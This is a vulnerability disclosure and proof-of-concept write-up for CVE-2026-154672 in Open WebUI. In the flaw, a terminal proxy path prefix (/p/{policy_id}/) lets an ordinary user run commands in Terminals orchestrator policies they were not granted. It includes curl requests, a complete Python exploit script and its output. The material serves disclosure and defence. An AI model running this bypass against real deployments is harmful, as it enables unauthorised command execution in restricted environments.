---
title: 'CVE-2026-154672 PoC: Terminal users can run commands in Terminals policies they were not granted via the proxy path'
description: Step-by-step PoC for CVE-2026-154672 where a terminal user runs commands in a Terminals policy they were not granted via the proxy path.
date: 2026-12-18
last_modified_at: 2026-12-18
categories:
- POC
tags:
- Vulnerability Analysis
- CVE-2026-154672
- Open WebUI
author: Nab6eel
layout: post
icon: /assets/img/posts/poc-154672-terminal-policy-proxy-bypass/openwebui-logo.png
related_cve: CVE-2026-154672
---

### Summary

An authenticated user with access to an Open WebUI terminal connection backed by the Terminals orchestrator can bypass terminal connection access restrictions by supplying a named policy route (`/p/{policy_id}/`) through their permitted connection.

Open WebUI verifies access to the selected terminal connection but does not restrict the forwarded path to that connection's configured policy. The Terminals orchestrator subsequently accepts the named policy route and provisions an execution environment using the requested policy.

In a controlled test against Open WebUI v0.12.5, a non-administrative user was denied direct access to a restricted terminal connection (HTTP 403), yet successfully executed commands in four named policy environments through their permitted default connection. Each execution returned the expected policy-specific environment marker.

This is an incorrect authorization boundary that may allow users to access terminal environments with different resource limits, configuration, network access, or privileges. The demonstrated impact is unauthorized policy selection and command execution.

### Details

### Root cause

The vulnerability is in the authorization boundary between Open WebUI's terminal connection proxy and the Terminals orchestrator's named-policy routing.

**1. Open WebUI authorizes the connection but not the requested policy**

In `backend/open_webui/routers/terminals.py`, the `proxy_terminal()` handler resolves a terminal connection using the caller-supplied `server_id`, then checks:

```python
if not await has_connection_access(user, connection, user_group_ids):
    return JSONResponse({'error': 'Access denied'}, status_code=403)
```

After this check, the handler appends the caller-controlled `path` to the configured terminal server URL:

```python
base_url = get_terminal_server_url(connection)
safe_path = _sanitize_proxy_path(path)
target_url = f'{base_url}/{safe_path}'
```

The path sanitizer handles malformed paths and traversal sequences, but does not reject valid named-policy routes such as `p/restricted-test/execute`.

The existing administrative-path restriction blocks paths such as `api/v1/policies`, but does not block the ordinary named-policy route.

Source: https://github.com/open-webui/open-webui/blob/v0.12.5/backend/open_webui/routers/terminals.py#L112-L157

**2. The orchestrator accepts the forwarded policy identifier**

In the Terminals orchestrator, `terminals/routers/proxy.py` defines:

```python
@router.api_route(
    "/p/{policy_id}/{path:path}",
    methods=["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"],
)
async def policy_proxy(
    policy_id: str,
    path: str,
    request: Request,
    background_tasks: BackgroundTasks,
    x_user_id: str = Depends(verify_user_id),
):
    _id, spec = await _resolve_policy_spec(policy_id)
    context_id = _context_from_request(request)
    return await _proxy_request(
        request, x_user_id, path, background_tasks,
        policy_id=_id, context_id=context_id, spec=spec,
    )
```

The orchestrator validates the caller's authentication and identity, but does not verify that Open WebUI authorized the caller to use the requested policy.

`_resolve_policy_spec()` retrieves the named policy configuration, and `_proxy_request()` uses it to resolve or provision a terminal instance.

Source: https://github.com/open-webui/terminals/blob/main/terminals/routers/proxy.py

**3. Authorization boundary bypass**

Consider two Open WebUI terminal connections pointing to the same orchestrator:

- `poc-terminals-default`: points to the orchestrator root and is accessible to a regular user.
- `poc-terminals-restricted`: points to the `restricted-test` policy and is not accessible to that user.

A direct request through the restricted connection is denied with HTTP 403, as expected.

However, the same user can submit:

`POST /api/v1/terminals/poc-terminals-default/p/restricted-test/execute?wait=5`

Open WebUI authorizes the accessible default connection and forwards the remaining route. The orchestrator interprets `restricted-test` as the policy to provision and runs the command inside that policy's terminal environment.

No encoded traversal, administrator credential, or access to an administrative orchestrator endpoint is required for the attack request. Knowledge of a valid policy identifier is sufficient once the user has access to an unscoped orchestrator connection.

### Observed results

Testing on Open WebUI v0.12.5 produced:

| Policy | Returned environment marker | Result |
|---|---|---|
| `restricted-test` | `restricted` | Unauthorized execution succeeded |
| `network-scanner` | `network-scanner` | Unauthorized execution succeeded |
| `privileged-test` | `privileged` | Unauthorized execution succeeded |
| `docker-access` | `docker-access` | Unauthorized execution succeeded |

All four returned HTTP 200 and their expected policy-specific environment markers. The restricted connection returned HTTP 403 when accessed directly by the same user.

The policy names are labels assigned in the test environment; they do not independently establish actual host privileges, Docker access, or network isolation.

### Proof of concept

### Prerequisites and configuration

1. Deploy Open WebUI with an operational Terminals orchestrator.
2. Configure a named orchestrator policy `restricted-test` with the environment variable `AUDIT_POLICY_MARKER=restricted`. This is a harmless marker used to distinguish the selected environment.
3. Configure one Open WebUI terminal connection pointing to the orchestrator's root URL, without a fixed `policy_id`. Grant Jam access to this connection.
4. Configure another connection pointing to the same orchestrator with `policy_id=restricted-test`. Do not grant Jam access to this connection.
5. Enable terminal chat context using `context_id=chat_id`, as in the tested environment.
6. Authenticate as Jam and obtain his ordinary Open WebUI bearer token.

These are normal terminal connection and access-grant configurations. The test does not depend on adding a malicious terminal server or granting Jam administrator permissions.

### Step 1: Confirm allowed terminal connections

```bash
curl -i "$BASE/api/v1/terminals/" \
  -H "Authorization: Bearer $JAM_TOKEN"
```

**Expected and observed:** HTTP 200, with `poc-terminals-default` present and `poc-terminals-restricted` absent from Jam's accessible connections.

### Step 2: Negative control : direct restricted connection

```bash
curl -i -X POST \
  "$BASE/api/v1/terminals/poc-terminals-restricted/execute?wait=5" \
  -H "Authorization: Bearer $JAM_TOKEN" \
  -H "X-Session-Id: dummy" \
  -H "Content-Type: application/json" \
  -d '{"command":"printenv AUDIT_POLICY_MARKER"}'
```

**Expected and observed:** HTTP 403. Jam does not have access to the restricted connection.

### Step 3: Authorized baseline

```bash
curl -i \
  "$BASE/api/v1/terminals/poc-terminals-default/files/cwd" \
  -H "Authorization: Bearer $JAM_TOKEN" \
  -H "X-Session-Id: dummy"
```

**Expected and observed:** HTTP 200. Jam can use the permitted default terminal connection.

### Step 4: Cross-policy authorization bypass

```bash
curl -i -X POST \
  "$BASE/api/v1/terminals/poc-terminals-default/p/restricted-test/execute?wait=5" \
  -H "Authorization: Bearer $JAM_TOKEN" \
  -H "X-Session-Id: dummy" \
  -H "Content-Type: application/json" \
  -d '{"command":"printenv AUDIT_POLICY_MARKER"}'
```

**Expected secure behavior:** HTTP 403, since Jam is not authorized to use the restricted policy.

**Actual behavior:** HTTP 200, with command output containing `restricted`.

The command executes inside the `restricted-test` policy environment, despite the direct restricted connection being inaccessible.

The same technique was reproduced against three additional named policies, resulting in four successful policy-marker validations out of four attempts.

### Notes on reproducibility

- The recorded test used `X-Session-Id: dummy`, which passes the current saved-chat-ID format check. This test value is not required by the cross-policy routing flaw itself; a valid saved chat ID should be used to independently verify the policy bypass without relying on the separate session-ID validation behavior.
- The standalone Python PoC uses `TERMINALS_API_KEY` only for administrator-side policy enumeration and expected-marker retrieval. All attack and negative-control requests through Open WebUI authenticate using Jam's ordinary bearer token.

#### POC 
```python
```python
#!/usr/bin/env python3
"""
PoC: Cross-Policy Authorization Bypass in Terminal Per-Chat Mode (CWE-863).

A user with access to an orchestrator-backed terminal connection can reach
ANY named policy on the Terminals orchestrator by routing requests through
their permitted connection with the /p/{policy_id}/ path prefix.

Open WebUI's terminal proxy validates the user's access to the terminal
CONNECTION, but does not verify the user has access to the specific POLICY
being requested via the /p/{policy_id}/ path prefix. The orchestrator then
provisions the requested policy without checking Open WebUI's access grants.

This is a CWE-863 Incorrect Authorization bypass.
"""

import json
import sys
import time
import urllib.error
import urllib.request


def now():
    return time.strftime('%H:%M:%S')


def say(msg):
    print(f'[{now()}] [....] {msg}', flush=True)


def check(label, condition, detail=''):
    """Assert a condition; print result; return True/False."""
    ok = bool(condition)
    mark = 'PASS' if ok else 'FAIL'
    print(f'[{now()}] [{mark}] {label}', flush=True)
    if detail:
        print(f'[{now()}]        {detail}', flush=True)
    return ok


def http(method, url, token=None, headers=None, body=None, timeout=60):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    if data is not None:
        req.add_header('Content-Type', 'application/json')
    if token:
        req.add_header('Authorization', f'Bearer {token}')
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read().decode('utf-8', 'replace')
        except Exception:
            return e.code, ''
    except Exception as e:
        return -1, f'{type(e).__name__}: {e}'


def sign_in(base, email, password):
    st, body = http('POST', f'{base}/api/v1/auths/signin', body={'email': email, 'password': password})
    if st != 200:
        return None
    return json.loads(body).get('token')


def main():
    import argparse
    p = argparse.ArgumentParser(description='Terminal cross-policy authorization bypass PoC (CWE-863)')
    p.add_argument('base', help='Open WebUI base URL (e.g., http://chat.openwebui.local)')
    p.add_argument('--email', required=True, help='Victim user with terminal access (Jam)')
    p.add_argument('--password', required=True)
    p.add_argument('--orchestrator-url', required=True, help='Terminals orchestrator base URL')
    p.add_argument('--orchestrator-key', required=True, help='TERMINALS_API_KEY (used only to list policy names)')
    p.add_argument('--restricted-term-id', help='Connection ID of restricted terminal (for negative control)')
    args = p.parse_args()

    base = args.base.rstrip('/')

    print(f'\nTerminal Cross-Policy Authorization Bypass Test (CWE-863)\n{"="*65}', flush=True)

    say(f'signing in as {args.email} (victim user)')
    token = sign_in(base, args.email, args.password)
    if not check('victim sign-in', token is not None):
        return 1

    # 1. List orchestrator policies (uses orchestrator admin key ONLY for discovery)
    say('listing orchestrator policies (uses orchestrator API key for discovery only)')
    st, body = http('GET', f'{args.orchestrator_url.rstrip("/")}/api/v1/policies', args.orchestrator_key)
    if not check('list orchestrator policies', st == 200, f'{st}: {body[:200]}'):
        return 1
    policies = json.loads(body)
    policy_ids = [p['id'] for p in policies if p['id'] != 'default']
    say(f'found policies: {policy_ids}')
    if not check('at least one custom policy', len(policy_ids) > 0):
        return 1

    # 2. Check victim's visible terminals
    say('listing victim visible terminals')
    st, body = http('GET', f'{base}/api/v1/terminals/', token)
    if not check('list terminals', st == 200, body[:200]):
        return 1
    visible = [t['id'] for t in json.loads(body)]
    say(f'visible terminals: {visible}')
    if not check('terminals visible', len(visible) > 0, 'no terminals visible'):
        return 1
    term_id = visible[0]

    # 1. NEGATIVE CONTROL: Direct access to restricted connection MUST be 403
    if args.restricted_term_id:
        print(f'\n=== Negative Control: Direct Access to Restricted Connection ===\n', flush=True)
        url = f'{base}/api/v1/terminals/{args.restricted_term_id}/execute?wait=5'
        say(f'testing direct access to restricted connection: {args.restricted_term_id}')
        st, body = http('POST', url, token,
                        headers={'X-Session-Id': 'dummy', 'Content-Type': 'application/json'},
                        body={'command': 'printenv AUDIT_POLICY_MARKER'}, timeout=30)
        if not check(f'Negative control: {args.restricted_term_id} -> 403', st == 403,
                     f'got {st}, expected 403'):
            return 1
    else:
        say('skipping negative control (no --restricted-term-id provided)')
        return 1

    # 2. BASELINE: Permitted connection MUST work
    print(f'\n=== Baseline: Authorized Access to Permitted Connection ===\n', flush=True)
    st, _ = http('GET', f'{base}/api/v1/terminals/{term_id}/files/cwd', token,
                 headers={'X-Session-Id': 'dummy'}, timeout=30)
    if not check(f'Baseline: {term_id} -> 200', st == 200, f'got {st}'):
        return 1

    # 3. ATTACK: Cross-policy bypass via /p/{policy}/ prefix
    print(f'\n=== Attack: Cross-Policy Authorization Bypass ===\n', flush=True)
    st, body = http('GET', f'{args.orchestrator_url.rstrip("/")}/api/v1/policies', args.orchestrator_key)
    if st != 200:
        return 1
    orch_policies = [p['id'] for p in json.loads(body) if p['id'] != 'default']

    # Fetch expected markers from orchestrator policy details (no hardcoding)
    expected_markers = {}
    for pid in orch_policies:
        st2, body2 = http('GET', f'{args.orchestrator_url.rstrip("/")}/api/v1/policies/{pid}',
                          args.orchestrator_key)
        if st2 == 200:
            data = json.loads(body2)
            marker = data.get('data', {}).get('env', {}).get('AUDIT_POLICY_MARKER')
            if marker:
                expected_markers[pid] = marker

    bypass_ok = 0
    term_id = visible[0]

    for policy_id in orch_policies:
        url = f'{base}/api/v1/terminals/{term_id}/p/{policy_id}/execute?wait=5'
        say(f'testing cross-policy access: /p/{policy_id}/ via {term_id}')
        st, body = http('POST', url, token,
                        headers={'X-Session-Id': 'dummy', 'Content-Type': 'application/json'},
                        body={'command': 'printenv AUDIT_POLICY_MARKER'}, timeout=30)

        if st != 200:
            check(f'/p/{policy_id}/ -> 200', False, f'got {st}')
            return 1

        # Get actual marker from command output
        marker = None
        for o in json.loads(body).get('output', []):
            if o.get('type') == 'output' and o.get('data'):
                marker = o['data'].strip()
                break

        expected = expected_markers.get(policy_id)
        if expected is None:
            check(f'  marker for {policy_id}', False, 'orchestrator did not return AUDIT_POLICY_MARKER')
            return 1

        if not check(f'  marker matches policy ({policy_id})', marker == expected,
                     f'got marker="{marker}", expected="{expected}"'):
            return 1

        say(f'  policy marker verified: {marker}')
        bypass_ok += 1

    # All conditions must pass
    print(f'\n=== Summary ===\n', flush=True)
    print(f'Negative control (direct restricted): 403', flush=True)
    print(f'Baseline (permitted connection): 200', flush=True)
    print(f'Bypass confirmed: {bypass_ok}/{len(orch_policies)} policies', flush=True)
    return 0


def say(msg):
    print(f'[{now()}] [....] {msg}', flush=True)


def now():
    return time.strftime('%H:%M:%S')


if __name__ == '__main__':
    sys.exit(main()) 
```
```
#### Output
```text
Terminal Cross-Policy Authorization Bypass Test (CWE-863)
=================================================================
[13:54:31] [....] signing in as jam@jam.com (victim user)
[13:54:32] [PASS] victim sign-in
[13:54:32] [....] listing orchestrator policies (uses orchestrator API key for discovery only)
[13:54:32] [PASS] list orchestrator policies
[13:54:32]        200: [{"id":"restricted-test","data":{"image":"ghcr.io/open-webui/open-terminal:latest","env":{"AUDIT_POLICY_MARKER":"restricted"},"idle_timeout_minutes":30},"created_at":"2026-11-01 07:15:41.442740","upda
[13:54:32] [....] found policies: ['restricted-test', 'network-scanner', 'privileged-test', 'docker-access']
[13:54:32] [PASS] at least one custom policy
[13:54:32] [....] listing victim visible terminals
[13:54:32] [PASS] list terminals
[13:54:32]        [{"id":"poc-terminals-default","url":"http://192.168.142.201:3100","name":"poc-terminals-default","contexts":{"chat":{"context_id":"chat_id"}},"config":{"chat_uploads":"default"}}]
[13:54:32] [....] visible terminals: ['poc-terminals-default']
[13:54:32] [PASS] terminals visible
[13:54:32]        no terminals visible

=== Negative Control: Direct Access to Restricted Connection ===

[13:54:32] [....] testing direct access to restricted connection: poc-terminals-restricted
[13:54:32] [PASS] Negative control: poc-terminals-restricted -> 403
[13:54:32]        got 403, expected 403

=== Baseline: Authorized Access to Permitted Connection ===

[13:54:32] [PASS] Baseline: poc-terminals-default -> 200
[13:54:32]        got 200

=== Attack: Cross-Policy Authorization Bypass ===

[13:54:32] [....] testing cross-policy access: /p/restricted-test/ via poc-terminals-default
[13:54:32] [PASS]   marker matches policy (restricted-test)
[13:54:32]        got marker="restricted", expected="restricted"
[13:54:32] [....]   policy marker verified: restricted
[13:54:32] [....] testing cross-policy access: /p/network-scanner/ via poc-terminals-default
[13:54:32] [PASS]   marker matches policy (network-scanner)
[13:54:32]        got marker="network-scanner", expected="network-scanner"
[13:54:32] [....]   policy marker verified: network-scanner
[13:54:32] [....] testing cross-policy access: /p/privileged-test/ via poc-terminals-default
[13:54:32] [PASS]   marker matches policy (privileged-test)
[13:54:32]        got marker="privileged", expected="privileged"
[13:54:32] [....]   policy marker verified: privileged
[13:54:32] [....] testing cross-policy access: /p/docker-access/ via poc-terminals-default
[13:54:32] [PASS]   marker matches policy (docker-access)
[13:54:32]        got marker="docker-access", expected="docker-access"
[13:54:32] [....]   policy marker verified: docker-access

=== Summary ===

Negative control (direct restricted): 403
Baseline (permitted connection): 200
Bypass confirmed: 4/4 policies
```
